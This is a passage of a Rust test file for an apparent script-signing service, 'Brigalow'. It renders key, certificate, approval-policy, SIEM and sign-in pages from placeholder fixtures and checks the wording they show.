                    ..overview("priya")
                }
                .render(),
            ),
        ),
        ("keys-setup", {
            let key = signing_key(101, KeyState::Generated, Purpose::Intake);
            let project = (key.project, "Internal scripts".to_string());
            let mut fresh = key.clone();
            (fresh.trust, fresh.anchor) = (TrustTier::Untrusted, None);
            let mut page = crate::manage::keys_view(
                Shell { role: "Key custodian".into(), ..administrator("keys") },
                &[fresh.clone()],
                std::slice::from_ref(&project),
                None,
                &Default::default(),
                &Default::default(),
                true,
                NOW,
                Default::default(),
                None,
            );
            let used = [(project.0, "scripts-auto".to_string(), Uses::AUTOMATIC)];
            page.setup = crate::manage::setup_steps(&[fresh], &[], &used, false, false);
            render(page.render())
        }),
        ("key-request", {
            let mut key = signing_key(101, KeyState::Generated, Purpose::Intake);
            (key.trust, key.anchor) = (TrustTier::Untrusted, None);
            let mut page = key_page(&key, false);
            page.certs.clear();
            let line = "MIIEFjCCAn4CAQAwRTEoMCYGA1UEAwwfRXhhbXBsZSBEZXBhcnRtZW50IFNjcmlw\n";
            page.csr_pem = Some(format!("-----BEGIN CERTIFICATE REQUEST-----\n{}-----END CERTIFICATE REQUEST-----\n", line.repeat(6)));
            render(page.render())
        }),
        ("key-doubts", {
            let mut page = key_page(&signing_key(101, KeyState::Certified, Purpose::Intake), false);
            page.asked = Some(crate::manage::Asked {
                who: "Cam Lee".into(),
                at: When(NOW - 14 * 86_400),
                subject: Some("CN=Example Department Script Signing, O=Example Department".into()),
            });
            page.loaded = Some(("Jo Nguyen".into(), When(NOW - 3600)));
            page.certs[0].subject = "CN=Jo Nguyen,OU=Staff,DC=example".into();
            page.doubts = vec!["It\u{2019}s issued to \u{201c}Jo Nguyen\u{201d}, and you asked for \u{201c}Example Department Script Signing\u{201d}. Windows shows people that name as the publisher. If it\u{2019}s wrong, ask your authority to issue it again from the same request, and to keep the name that\u{2019}s in it.".into()];
            render(page.render())
        }),
        ("pairs", {
            let pair = |author: &str, reviewer: &str, files, quick| brigalow_store::register::Pair {
                author: author.into(),
                reviewer: reviewer.into(),
                files,
                quick,
            };
            let all = [pair("sam", "alex", 41, 3), pair("jo", "alex", 12, 0), pair("alex", "sam", 9, 7)];
            let people = people("");
            let rows = crate::register::pair_rows(&all, &people);
            assert_eq!(rows.iter().map(|r| r.back).collect::<Vec<_>>(), [9, 0, 41]);
            render(crate::register::PairsTemplate { shell: administrator("scripts"), days: 90, rows }.render())
        }),
        ("numbers", {
            let count = |name: &str, n| (name.to_string(), n);
            let numbers = brigalow_store::register::Numbers {
                ended: [
                    count("automatic", 212),
                    count("approved", 74),
                    count("rejected", 11),
                    count("blocked", 19),
                    count("withdrawn", 3),
                    count("expired", 2),
                    count("waiting", 6),
                ]
                .into(),
                different: 298,
                half: Some(3 * 3600 + 1500),
                longest: Some(6 * 86_400 + 7300),
                deciders: vec![("alex".into(), 71), ("jo".into(), 14)],
            };
            let period = serde_json::from_value(serde_json::json!({"from":"2026-12-01","to":"2026-12-31"}));
            let mut page = crate::register::NumbersTemplate::new(administrator("scripts"), &period.unwrap(), &numbers, &people(""));
            assert_eq!((page.total, page.rows.len()), (327, 9));
            assert_eq!(page.half.as_deref(), Some("3 hours 25 minutes"));
            assert_eq!(page.longest.as_deref(), Some("6 days 2 hours"));
            assert!(!render(page.render()).contains("still needed"));
            page.care = Some(crate::register::Care { answered: 41, soon: 9, overdue: 3 });
            render(page.render())
        }),
        ("script-opened", {
            let mut page = script(Sample::Waiting, "alex");
            page.opened_by = Some(("Jo Nguyen (jo@example.gov.au)".into(), When(NOW - 240)));
            render(page.render())
        }),
        ("script-twin-waiting", {
            let mut page = script(Sample::Waiting, "alex");
            page.twin = Some((Uuid::from_u128(12), "Jo Nguyen (jo@example.gov.au)".into(), None));
            render(page.render())
        }),
        ("script-loaded-by", {
            let mut page = script(Sample::Waiting, "alex");
            page.loaded_by = vec![
                (Uuid::from_u128(13), "Remove-StaleFolders.ps1".into(), Some(When(NOW - 9 * 86_400)), true),
                (Uuid::from_u128(16), "Move-Archive.ps1".into(), None, false),
            ];
            render(page.render())
        }),
        ("script-never-read", {
            let mut page = script(Sample::Waiting, "alex");
            page.never_read.files = vec![(Uuid::from_u128(15), "Common.ps1".into()), (Uuid::from_u128(14), "lib/Paths.psm1".into())];
            render(page.render())
        }),
        ("script-too-many-names", {
            let mut page = script(Sample::Waiting, "alex");
            page.never_read.more = true;
            render(page.render())
        }),
        ("script-twin", {
            let mut page = script(Sample::Waiting, "alex");
            page.twin = Some((Uuid::from_u128(12), "Jo Nguyen (jo@example.gov.au)".into(), Some(When(NOW - 3600))));
            render(page.render())
        }),
        ("script-rules", {
            let mut page = script(Sample::Signed, "drew");
            page.rules = Some((
                "scripts-review".into(),
                "1, from anyone with the Approver role".into(),
                Some("Nothing. A person had to read every file"),
            ));
            render(page.render())
        }),
        ("key-detail", {
            render(key_page(&signing_key(101, KeyState::Certified, Purpose::Release), false).render())
        }),
        ("key-disabled", {
            let mut page = key_page(&signing_key(103, KeyState::Disabled, Purpose::Intake), false);
            page.notice = Some(("Key disabled".into(), "Brigalow won\u{2019}t sign anything with it from now on.".into()));
            page.stays_on = Some("Brigalow stopped using this key, but isn\u{2019}t allowed to turn it off in Azure Key Vault. It\u{2019}s still on there, as script-signing, version 4f1c8a7e2b9d4c60a1e35d7b9c02f684. Don\u{2019}t turn that off yet: Brigalow can\u{2019}t start while it\u{2019}s connected to a key that\u{2019}s off. First switch to a new key and disconnect this one. SOP 9 in the Standard Operating Procedures has the steps.".into());
            render(page.render())
        }),
        ("key-revoked", {
            let mut page = key_page(&signing_key(101, KeyState::Disabled, Purpose::Intake), false);
            let said = Some(brigalow_crypto::revocation::Standing::Revoked);
            page.revoked = crate::manage::Revoked::of(said, &[]);
            render(page.render())
        }),
        ("key-not-sure", {
            let mut page = key_page(&signing_key(101, KeyState::Active, Purpose::Intake), false);
            let said = Some(brigalow_crypto::revocation::Standing::Unknown);
            page.revoked = crate::manage::Revoked::of(said, &["pki.example".into()]);
            render(page.render())
        }),
        ("key-artifact-signing", {
            let mut key = signing_key(102, KeyState::Generated, Purpose::Intake);
            key.profile_ekus = vec!["1.3.6.1.4.1.311.97.1".into()];
            render(key_page(&key, true).render())
        }),
        ("policies", policies_page(false)),
        ("policies-key-off", policies_page(true)),
        ("policies-build-records", render(policies_with_records().render())),
        ("policies-missing", policies_named(false, "Uploads")),
        ("policies-several-services", {
            let mut page = policies_with(false, false, "uploads", &services(&["entra", "okta"]));
            let mut said = "Uploads for review use it. There\u{2019}s nothing else to set up for it.".to_string();
            let mut policy = any_policy("payroll-reviewed", Uuid::from_u128(1));
            policy.approval = Some(Rule { approvers: vec![directory_group("payroll-approvers")], required: 2, ttl_seconds: 60 });
            crate::manage::groups_count_from_now(&mut said, &policy);
            page.notice = Some(("Policy created".into(), said));
            page.entered = crate::manage::Entered(vec![("review".into(), "groups".into()), ("approver_groups".into(), "CN=Reviewers,OU=Groups,DC=corp".into())]);
            render(page.render())
        }),
        (
            "error-not-in-the-group",
            render(
                ErrorTemplate {
                    marking: None,
                    heading: "You can\u{2019}t decide about this one",
                    support: None,
                    advice: format!("Nothing was decided. {}", for_a_group(vec![Role::Approver])).into(),
                    actions: vec![("/orgs/x/scripts/1".into(), "Go back"), ("/orgs/x/requests".into(), "Back to Approvals")],
                }
                .render(),
            ),
        ),
        ("users-group-gaps", {
            let mut page = users_with_teams(None);
            let mut policy = any_policy("payroll-reviewed", Uuid::from_u128(1));
            policy.approval = Some(Rule { approvers: vec![directory_group("payroll-approvers")], required: 2, ttl_seconds: 60 });
            page.gaps = crate::teams::group_gaps(Uuid::from_u128(7), &[], &[("payroll-reviewed".into(), policy)], &services(&["entra"]));
            render(page.render())
        }),
        ("policies-by-kind", render(policies_by_kind(Some(2)).render())),
        ("policies-program-missing", render(policies_by_kind(None).render())),
        ("marked", {
            let mut page = list("sam", Show::All, rows("sam"));
            page.shell.marking = Some(crate::marking::Marking::OfficialSensitive);
            render(page.render())
        }),
        ("policies-waiting", {
            let mut page = policies_template(false, "uploads");
            let waiting = |id: u128, row: usize, yours: bool| crate::manage::Waiting {
                id: Uuid::from_u128(id),
                timestamp: "Needed",
                named: if yours {
                    vec![]
                } else {
                    vec!["Alex Nguyen".into(), "Jo Campbell".into(), "Sam Riley".into()]
                },
                by: if yours { "You" } else { "Priya Shah" }.into(),
                algorithms: vec!["RSA-3072 with SHA-256".into()],
                attestation_key: None,
                at: When(NOW - 3600),
                yours,
                can_decide: true,
                row: policies_template(false, "uploads").policies.swap_remove(row),
            };
            page.waiting = vec![waiting(301, 2, false), waiting(302, 1, true)];
            page.policies.truncate(1);
            page.second_person = true;
            render(page.render())
        }),
        ("key-second-person", {
            let mut page = key_page(&signing_key(101, KeyState::Certified, Purpose::Intake), false);
            page.can_activate = false;
            page.activate_hint = Some("You loaded this certificate, so a second key custodian has to check it and activate the key.".into());
            render(page.render())
        }),
        ("key-in-use", {
            let key = signing_key(103, KeyState::Active, Purpose::Intake);
            let used = [("uploads", Uses::AUTOMATIC), ("uploads-reviewed", Uses::REVIEWED)];
            let mut policies = used.map(|(name, _)| upload_policy(200, name, &key));
            policies[1].id = Uuid::from_u128(201);
            let used = used.map(|(name, uses)| (key.project, name.to_string(), uses));
            render(key_page(&key, false).with_in_use(&policies, &key, &used, NOW).with_waiting(3).with_signed(312, 12).with_computers().render())
        }),
        (
            "siem",
            render(
                siem(vec![connection("Microsoft Sentinel", "Microsoft Sentinel", "Brigalow_CL", 0, None)])
                    .render(),
            ),
        ),
        (
            "siem-several",
            render(
                siem(vec![
                    connection("Security operations", "Microsoft Sentinel", "Brigalow_CL", 0, None),
                    connection("Data centre", "Syslog", "siem.example.gov.au, port 6514", 2, None),
                    connection("Archive", "Syslog", "logs.example.gov.au, port 6514", 0, None),
                    connection("Backup", "Splunk", "splunk.example.gov.au", 37, Some("It refused Brigalow\u{2019}s credentials.")),
                ])
                .render(),
            ),
        ),
        ("siem-none", render(siem(vec![]).render())),
        ("request", render(request(false, false).render())),
        ("request-rejected", render(request(false, true).render())),
        ("request-script", render(request(true, false).render())),
        (
            "project",
            render(ProjectTemplate { shell: shell(""), id, name: "Internal scripts" }.render()),
        ),
        (
            "sign-in",
            render(SignInTemplate { options: vec![("/auth/x/entra/login".into(), "Sign in".into())] }.render()),
        ),
        (
            "sign-in-elsewhere",
            render(SignInTemplate { options: vec![] }.render()),
        ),
        (
            "sign-in-complete",
            render(CompleteTemplate { org: id, provider: "entra", state: "s", code: "c" }.render()),
        ),
        (
            "error",
            render(
                ErrorTemplate {
                    marking: None,
                    heading: "Page not found",
                    support: None,
                    advice: "It may not exist, or your account may not be allowed to see it.".into(),
                    actions: vec![("/orgs/x".into(), "Back to Brigalow")],
                }
                .render(),
            ),
        ),
        (
            "sign-in-signed-out",
            render(
                ErrorTemplate {
                    marking: None,
                    heading: "You\u{2019}re signed out",
                    support: None,
                    advice: crate::web::signed_out_advice(false).into(),
                    actions: vec![("/a".into(), "Sign in"), ("/b".into(), "Use a different account")],
                }
                .render(),
            ),
        ),
        (
            "sign-in-signed-out-everywhere",
            render(
                ErrorTemplate {
                    marking: None,
                    heading: "You\u{2019}re signed out",
                    support: None,
                    advice: crate::web::signed_out_advice(true).into(),
                    actions: vec![("/a".into(), "Sign in"), ("/b".into(), "Use a different account")],
                }
                .render(),
            ),
        ),
        (
            "sign-in-no-access",
            render(
                ErrorTemplate {
                    marking: Some(crate::marking::Marking::Official),
                    heading: "You don\u{2019}t have access yet",
                    support: None,
                    advice: "You signed in as kim.tran@example.gov.au. Ask a Brigalow administrator to give you access. They can already see your name in their list of users.".into(),
                    actions: vec![("/a".into(), "Try again"), ("/b".into(), "Use a different account")],
                }
                .render(),
            ),
        ),
        (
            "sign-in-failed",
            render(
                ErrorTemplate {
                    marking: None,
                    heading: "Sign-in didn\u{2019}t finish",
                    support: None,
                    advice: "Try again, or use a different account. If it still doesn\u{2019}t work, ask your administrator whether your account has access.".into(),
                    actions: vec![("/a".into(), "Sign in again"), ("/b".into(), "Use a different account")],
                }
                .render(),
            ),
        ),
    ]
}
fn signing_key(id: u128, state: KeyState, purpose: Purpose) -> KeyRecord {
    KeyRecord {
        key: brigalow_core::keys::Key {
            id: Uuid::from_u128(id << 96 | id),
            algorithm: brigalow_core::keys::Algorithm::Rsa3072,
            purpose,
        },
        project: Uuid::from_u128(2),
        backend: "hsm-sydney".into(),
        state,
        offline: false,
        trust: TrustTier::Private,
        anchor: Some("Example Code Signing Root".into()),
        public_key: vec![0x30, 0x82, 0x01, 0x22],
        chain: vec![],
        profile_ekus: vec![],
        revision: 1,
    }
}
const PIPELINE: &str = r#"["https://vstoken.dev.azure.com/55555555-0000-4000-8000-000000000000","p://example/tools/Sign scripts#66666666-0000-4000-8000-000000000000/12"]"#;
fn downloads(name: &str, who: &[&str]) -> crate::downloads::DownloadsTemplate {
    let entries: Vec<_> = who
        .iter()
        .enumerate()
        .map(|(n, actor)| {
            brigalow_core::audit::Entry::new(
                1 + n as u64,
                brigalow_core::audit::GENESIS.into(),
                brigalow_core::audit::Event {
                    org_id: Uuid::from_u128(1),
                    at: (NOW - 7200 * n as i64) * 1000,
                    actor: (*actor).into(),
                    action: "script.downloaded".into(),
                    subject: Uuid::from_u128(7).to_string(),
                    details: match *actor {
                        PIPELINE => serde_json::json!({ "signed_sha256": "c4".repeat(32), "run_id": (4343 - n).to_string(), "reference": format!("CHG003134{n}") }),
                        _ => serde_json::json!({ "signed_sha256": "c4".repeat(32) }),
                    },
                },
            )
            .unwrap()
        })
        .collect();
    let id = Uuid::from_u128(7);
    crate::downloads::DownloadsTemplate::new(
        administrator("scripts"),
        id,
        name.into(),
        &entries,
        &people("priya"),
    )
}
fn upload_policy(id: u128, name: &str, key: &KeyRecord) -> brigalow_core::policy::Policy {
    brigalow_core::policy::Policy {
        id: Uuid::from_u128(id),
        name: name.into(),
        project: key.project,
        key: key.key.id,
        purpose: Purpose::Intake,
        claims: Default::default(),
        algorithms: vec![brigalow_core::keys::Algorithm::Rsa3072],
        timestamp: brigalow_core::policy::Timestamp::Required,
        approval: None,
        gates: vec![],
        attestation: false,
        attestation_key: None,
        people_and_tokens: false,
        digest: Default::default(),
    }
}
/// The Policies page. If `off`, the key that uploads need has been turned off.
fn policies_page(off: bool) -> String {
    policies_named(off, "uploads")
}
/// `automatic` is what Brigalow is set to use for uploads, whether or not there's a policy with that name.
fn policies_template(off: bool, automatic: &str) -> crate::manage::PoliciesTemplate {
    policies_in(false, off, automatic)
}
const IDP: &str = "https://login.microsoftonline.com/example/v2.0";
/// A directory group as a policy names it.
fn directory_group(id: &str) -> String {
    brigalow_core::approvals::group_entry(IDP, id)
}
fn services(names: &[&str]) -> crate::people::Services {
    let issuer = |n: usize| match n {
        0 => IDP.to_string(),
        n => format!("https://idp-{n}.example.gov.au"),
    };
    let all = names.iter().enumerate();
    crate::people::Services(all.map(|(n, name)| (issuer(n), name.to_string())).collect())
}
pub(crate) fn any_policy(name: &str, project: Uuid) -> brigalow_core::policy::Policy {
    let mut key = signing_key(103, KeyState::Active, Purpose::Intake);
    key.project = project;
    upload_policy(200, name, &key)
}
fn policies_in(lab: bool, off: bool, automatic: &str) -> crate::manage::PoliciesTemplate {
    policies_with(lab, off, automatic, &services(&["entra"]))
}
fn policies_with(
    lab: bool,
    off: bool,
    automatic: &str,
    services: &crate::people::Services,
) -> crate::manage::PoliciesTemplate {
    let key = signing_key(100, KeyState::Active, Purpose::Release);
    let mut offline = signing_key(104, KeyState::Active, Purpose::Release);
    offline.offline = true;
    let uploads = signing_key(
        103,
        if off {
            KeyState::Disabled
        } else {
            KeyState::Active
        },
        Purpose::Intake,
    );
    // Left behind by an earlier change of key.
    let old = signing_key(105, KeyState::Retired, Purpose::Intake);
    let policy =
        |id, name: &str, approval, claims: &[(&str, &str)]| brigalow_core::policy::Policy {
            id: Uuid::from_u128(id),
            name: name.into(),
            project: key.project,
            key: if claims.is_empty() {
                uploads.key.id
            } else {
                key.key.id
            },
            purpose: if claims.is_empty() {
                Purpose::Intake
            } else {
                Purpose::Release
            },
            claims: claims
                .iter()
                .map(|(k, v)| ((*k).into(), (*v).into()))
                .collect(),
            algorithms: vec![brigalow_core::keys::Algorithm::Rsa3072],
            timestamp: brigalow_core::policy::Timestamp::Required,
            approval,
            gates: vec![],
            attestation: false,
            attestation_key: None,
            people_and_tokens: false,
            digest: Default::default(),
        };
    let rule = |approvers: &[&str], required| {
        Some(Rule {
            approvers: approvers.iter().map(|a| (*a).into()).collect(),
            required,
            ttl_seconds: 86400,
        })
    };
    let window = brigalow_core::windows::ReleaseWindow {
        id: Uuid::from_u128(300),
        name: "Release 1.4.0".into(),
        project: key.project,
        key: offline.key.id,
        starts_at: NOW - 1800,
        ends_at: NOW + 7200,
        cap: Some(10),
        used: 2,
        closed: false,
    };
    let reviewer = |actor: &str, name: &str, login: &str| crate::manage::Reviewer {
        actor: actor.into(),
        name: name.into(),
        login: login.into(),
        only: String::new(),
    };
    let mut policies = vec![
        policy(200, "uploads", None, &[]),
        policy(201, "uploads-reviewed", rule(&["role:approver"], 1), &[]),
        policy(
            202,
            "windows-release",
            rule(&["alex", "jo", "sam"], 2),
            &[
                ("repository", "example/tools"),
                ("ref", "refs/heads/main"),
                ("environment", "production"),
                ("ref_protected", "true"),
            ],
        ),
        policy(
            204,
            "payroll-reviewed",
            rule(&[&directory_group("payroll-approvers")], 2),
            &[],
        ),
    ];
    if off {
        policies.push(upload_policy(203, "uploads-2026", &old));
    }
    let mut view = crate::manage::policies_view(
        administrator("policies"),
        &[(key.project, "Internal scripts".into())],
        (
            &[uploads.clone(), key.clone(), offline, old.clone()],
            &Default::default(),
        ),
        &policies,
        &[window],
        &[
            (key.project, automatic.into(), Uses::AUTOMATIC),
            (key.project, "uploads-reviewed".into(), Uses::REVIEWED),
        ],
        services,
        vec![
            reviewer("alex", "Alex Nguyen", "alex.nguyen@example.gov.au"),
            reviewer("jo", "Jo Campbell", "jo.campbell@example.gov.au"),
        ],
        Default::default(),
        true,
        true,
        lab,
        NOW,
        None,
        None,
    );
    let offer = |id: &str, only: &str| {
        let entry = directory_group(id);
        crate::manage::ApproverGroup {
            id: services.group(brigalow_core::approvals::group_of(&entry).unwrap()),
            entry,
            only: only.into(),
        }
    };
    view.approver_groups = vec![
        offer("payroll-approvers", "Payroll"),
        offer("3f1c2a90-0000-4000-8000-000000000101", ""),
    ];
    view
}
/// Three policies for uploads: two with a key for build records, and the form for another.
fn policies_with_records() -> crate::manage::PoliciesTemplate {
    let key = signing_key(103, KeyState::Active, Purpose::Intake);
    let records = [106, 107, 108].map(|n| signing_key(n, KeyState::Active, Purpose::Attestation));
    let mut policies = ["only-builds", "everybody", "no-records"]
        .into_iter()
        .zip(220..)
        .map(|(name, id)| upload_policy(id, name, &key))
        .collect::<Vec<_>>();
    for (policy, record) in policies.iter_mut().zip(&records[..2]) {
        (policy.attestation, policy.attestation_key) = (true, Some(record.key.id));
    }
    policies[1].people_and_tokens = true;
    let keys: Vec<_> = std::iter::once(key.clone()).chain(records).collect();
    crate::manage::policies_view(
        administrator("policies"),
        &[(key.project, "Internal scripts".into())],
        (&keys, &Default::default()),
        &policies,
        &[],
        &[(key.project, "everybody".into(), Uses::AUTOMATIC)],
        &Default::default(),
        vec![],
        Default::default(),
        true,
        true,
        false,
        NOW,
        None,
        None,
    )
}
#[test]
fn a_policy_says_who_can_use_it_when_it_keeps_build_records() {
    let page = policies_with_records();
    let said: Vec<_> = page.policies.iter().map(|p| p.build_record).collect();
    assert_eq!(
        said,
        [
            "Keeps a build record, and only takes files from builds.",
            "Keeps a build record for files from builds.",
            ""
        ]
    );
    let html = page.render().unwrap();
    assert!(html.contains("name=\"people_and_tokens\" value=\"yes\" checked"));
    assert!(html.contains("Ticked, their files are signed without a build record."));
}
/// Programs have a policy of their own, with this many approvers.
fn policies_by_kind(approvers: Option<u16>) -> crate::manage::PoliciesTemplate {
    let key = signing_key(103, KeyState::Active, Purpose::Intake);
    let one = |id, name, required: Option<u16>| {
        let mut policy = upload_policy(id, name, &key);
        policy.approval = required.map(|required| Rule {
            approvers: vec!["role:approver".into()],
            required,
            ttl_seconds: 7 * 86_400,
        });
        policy
    };
    let programs = Uses {
        programs: true,
        ..Uses::default()
    };
    let used = [
        ("scripts-auto", Uses::AUTOMATIC),
        ("scripts-review", Uses::REVIEWED),
        ("programs-review", programs),
    ];
    crate::manage::policies_view(
        administrator("policies"),
        &[(key.project, "Internal scripts".into())],
        (std::slice::from_ref(&key), &Default::default()),
        &[
            one(210, "scripts-auto", None),
            one(211, "scripts-review", Some(1)),
            one(212, "programs-review", approvers),
        ],
        &[],
        &used.map(|(name, uses)| (key.project, name.into(), uses)),
        &Default::default(),
        vec![],
        Default::default(),
        true,
        true,
        false,
        NOW,
        None,
        None,
    )
}
/// AT-APR-09: directory group approvers render clearly in the policies table, waiting proposals, and form.
#[test]
fn directory_group_approvers_render_in_policies_table_proposal_and_form() {
    let mut page = policies_template(false, "uploads");
    let group_row = page
        .policies
        .iter()
        .find(|p| p.name == "payroll-reviewed")
        .unwrap();
    assert!(
        group_row
            .approval
            .starts_with("2 approvers from group payroll-approvers"),
        "{}",
        group_row.approval
    );
    page.waiting.push(crate::manage::Waiting {
        id: Uuid::from_u128(205),
        row: crate::manage::PolicyRow {
            name: "finance-reviewed".into(),
            project: "Finance".into(),
            purpose: "Uploads",
            key_id: Uuid::from_u128(103),
            key_short: "00000000".into(),
            key_note_tone: "",
            key_note: String::new(),
            key_why: "",
            timestamp: "Required",
            digest: None,
            approval: "2 approvers from groups fin-a, fin-b, within 24 hours".into(),
            uploads: Some("Not in use for uploads"),
            claims: vec![],
            gates: "None".into(),
            build_record: "",
            attestation_note_tone: "",
            attestation_note: String::new(),
        },
        timestamp: "Needed",
        named: vec![],
        by: "Priya Shah".into(),
        at: When(NOW - 300),
        yours: false,
        can_decide: true,
        algorithms: vec!["RSA-3072 with SHA-256".into()],
        attestation_key: None,
    });
    let html = page.render().unwrap();
    for expected in [
        "2 approvers from group payroll-approvers",
        "2 approvers from groups fin-a, fin-b, within 24 hours",
        "People in these directory groups",
        "name=\"approver_group\" value=\"group:[&#34;https://login.microsoftonline.com/example/v2.0&#34;,&#34;payroll-approvers&#34;]\"",
        "<code>payroll-approvers</code>",
        "One on each line. Commas can be part of a name.",
        "have to sign in again before they count",
        "Approver in Payroll",
        "name=\"approver_groups\"",
    ] {
        assert!(html.contains(expected), "missing {expected}");
    }
    assert!(
        !html.contains("Group: fin-a"),
        "small group list should not be duplicated after approval text"
    );
    // Nobody has to know about sign-in services where there's only one.
    assert!(!html.contains("approver_service") && !html.contains("(entra)"));
    let html = policies_with(false, false, "uploads", &services(&["entra", "okta"]))
        .render()
        .unwrap();
    for expected in [
        "2 approvers from group payroll-approvers (entra)",
        "<code>payroll-approvers (entra)</code>",
        "Where the groups you typed are from",
        "<option value=\"okta\">okta</option>",
    ] {
        assert!(html.contains(expected), "missing {expected}");
    }
}
/// AT-APR-09: what somebody reads about a request that's for a directory group they aren't in, and what the page says after a policy
/// with one is made.
fn for_a_group(roles: Vec<Role>) -> String {
    let rule = Rule {
        approvers: vec![directory_group("payroll-approvers")],
        required: 1,
        ttl_seconds: 86400,
    };
    let approval = Approval::new(rule, "sam".into(), NOW).unwrap();
    let mut alex = person("alex");
    alex.roles = roles;
    let people = people("alex").with(services(&["entra"]));
    crate::approvals::why_not(&approval, Uuid::nil(), &alex, &people).unwrap()
}
#[test]
fn a_group_is_named_in_refusals_and_after_a_policy_is_made() {
    let left = for_a_group(vec![Role::Approver]);
    assert!(left.starts_with("Its policy only lets people in group payroll-approvers approve it, and you weren\u{2019}t in it when you last signed in."), "{left}");
    let never = for_a_group(vec![Role::Auditor]);
    assert!(
        never.contains("they need the Approver role too. You don\u{2019}t have that."),
        "{never}"
    );
    assert!(!left.contains(IDP) && !never.contains(IDP));
    let mut policy = any_policy("payroll-reviewed", Uuid::from_u128(1));
    let said = |policy: &brigalow_core::policy::Policy| {
        let mut said = "It\u{2019}s used.".to_string();
        crate::manage::groups_count_from_now(&mut said, policy);
        said
    };
    assert_eq!(said(&policy), "It\u{2019}s used.");
    policy.approval = Some(Rule {
        approvers: vec![directory_group("payroll-approvers")],
        required: 1,
        ttl_seconds: 60,
    });
    assert!(
        said(&policy).contains(" Ask the people in its directory groups to sign out and in again.")
    );
}

/// AT-POL-07: each policy says which files it's for, and a wrong one says which files can't be signed.
#[test]
fn a_kind_of_file_can_have_a_policy_of_its_own() {
    let page = policies_by_kind(Some(2));
    let says: Vec<_> = page.policies.iter().map(|p| p.uploads.unwrap()).collect();
    assert_eq!(
        says,
        [
            "In use for uploads that pass every check",
            "In use for uploads a person has to approve, except programs",
            "In use for programs",
        ]
    );
    assert!(page.policies[2].approval.starts_with("2 approvers"));
    assert!(page.missing.is_empty() && page.render().unwrap().contains("In use for programs"));

    // It has no approvers, so nothing can use it. Everything else is still signed.
    let wrong = policies_by_kind(None).render().unwrap();
    for text in [
        "Programs can\u{2019}t be signed until this is fixed",
        "but it has no approvers or isn\u{2019}t for uploads",
        "<code data-whole>--program-policy</code>",
        "that\u{2019}s program_policy in",
    ] {
        assert!(wrong.contains(text), "{text}");
    }
    assert!(!wrong.contains("Uploads can\u{2019}t be signed") && !wrong.contains("--policies"));
    let uploads = policies_named(false, "Uploads");
    assert!(uploads.contains("Uploads can\u{2019}t be signed until this is fixed"));
    assert!(
        uploads.contains("<code data-whole>--policies</code>")
            && !uploads.contains("no approvers or")
    );
}
/// AT-POL-07: a new site is told about every policy it needs, and isn't ready until they're all there.
#[test]
fn a_new_site_needs_a_policy_for_each_kind_that_has_one() {
    let key = signing_key(1, KeyState::Active, Purpose::Intake);
    let uses = |macros, programs| Uses {
        macros,
        programs,
        ..Uses::default()
    };
    let one = |name: &str, uses| (key.project, name.to_string(), uses);
    let both = vec![one("a", Uses::AUTOMATIC), one("r", Uses::REVIEWED)];
    let with = |more: &[crate::intake::InUse]| [both.clone(), more.to_vec()].concat();
    let steps = |policies: &[brigalow_core::policy::Policy], used: &[_]| {
        crate::manage::setup_steps(std::slice::from_ref(&key), policies, used, false, false)
    };
    let said = |used: &[_]| steps(&[], used).unwrap()[4].detail;
    assert!(said(&both).contains("makes two policies"));
    for (more, text) in [
        (
            vec![one("m", uses(true, false))],
            "three policies that use it: one for harmless scripts, one for Office macros, and",
        ),
        (vec![one("p", uses(false, true))], "one for programs, and"),
        (
            vec![one("x", uses(true, true))],
            "one for Office macros and programs, and",
        ),
        (
            vec![one("m", uses(true, false)), one("p", uses(false, true))],
            "makes four policies",
        ),
    ] {
        assert!(said(&with(&more)).contains(text), "{text}");
    }
    let used = with(&[one("p", uses(false, true))]);
    let mut made = ["a", "r", "p"].map(|name| upload_policy(200, name, &key));
    let rule = Rule {
        approvers: vec!["role:approver".into()],
        required: 2,
        ttl_seconds: 604_800,
    };
    made[1].approval = Some(rule.clone());
    assert!(steps(&made[..2], &used).is_some());
    assert!(steps(&made, &used).is_some(), "it has no approvers");
    made[2].approval = Some(rule);
    assert!(steps(&made, &used).is_none());
}
fn policies_named(off: bool, automatic: &str) -> String {
    policies_template(off, automatic).render().unwrap()
}
impl crate::manage::KeyTemplate {
    fn with_computers(mut self) -> Self {
        let one = |what, store, file: &str, name: &str| crate::manage::ForComputers {
            name: name.into(),
            what,
            store,
            file: file.into(),
            link: "data:application/pkix-cert;base64,MIIB".into(),
        };
        let (root, issuing) = (
            "CN=Example Root,O=Example Department",
            "CN=Example Issuing CA,O=Example Department",
        );
        self.for_computers = vec![
            one(
                "Your authority\u{2019}s root",
                "Trusted Root Certification Authorities",
                "root.cer",
                root,
            ),
            one(
                "Issuing certificate",
                "Intermediate Certification Authorities",
                "issuing-1.cer",
                issuing,
            ),
            one(
                "Signing certificate",
                "Trusted Publishers",
                "signing.cer",
                "CN=Example Department Script Signing,O=Example Department",
            ),
        ];
        self
    }
}
fn key_page(record: &KeyRecord, managed: bool) -> crate::manage::KeyTemplate {
    let mut page = crate::manage::key_detail_view(
        Shell {
            role: "Key custodian".into(),
            ..administrator("keys")
        },
        record,
        "Internal scripts".into(),
        &[],
        true,
        managed,
        NOW,
        None,
        None,
        None,
    );
    let certificate = |role, subject: &str, days: i64| crate::manage::CertView {
        role,
        subject: subject.into(),
        issuer: "CN=Example Code Signing Root,O=Example".into(),
        serial: "4A:1F:09:C2:77".into(),
        sha256: vec!["9F"; 32].join(":"),
        not_before: When(NOW - 86_400),
        not_after: When(NOW + days * 86_400),
        expiry_tone: "ok",
        expiry_label: format!("{days} days left"),
        ekus: "Code signing (1.3.6.1.5.5.7.3.3)".into(),
    };
    if !managed {
        page.certs = vec![
            certificate(
                "Signing certificate",
                "CN=Example Code Signing,O=Example",
                212,
            ),
            certificate(
                "Issuer\u{2019}s certificate",
                "CN=Example Code Signing Root,O=Example",
                3400,
            ),
        ];
    }
    page
}
fn sent_again(same: bool, signed: Option<i64>) -> crate::intake::SentAgain {
    crate::intake::SentAgain {
        id: Uuid::from_u128(9),
        at: When(NOW - 600),
        same,
        signed: signed.map(When),
    }
}
/// A reviewer who opens the older of two files hears what became of the newer one.
#[test]
fn an_older_file_says_what_became_of_the_newer_one() {
    let all = pages();
    let page = |name: &str| &all.iter().find(|(n, _)| *n == name).unwrap().1;
    let waiting = page("script-review-newer");
    assert!(waiting.contains("sent another file with this name</h2>"));
    assert!(waiting.contains("Read it too, before you decide."));
    let signed = page("script-review-newer-signed");
    assert!(signed.contains("sent another file with this name, and it\u{2019}s signed</h2>"));
    assert!(signed.contains("signing this would bring the old one back"));
    let same = page("script-review-same-signed");
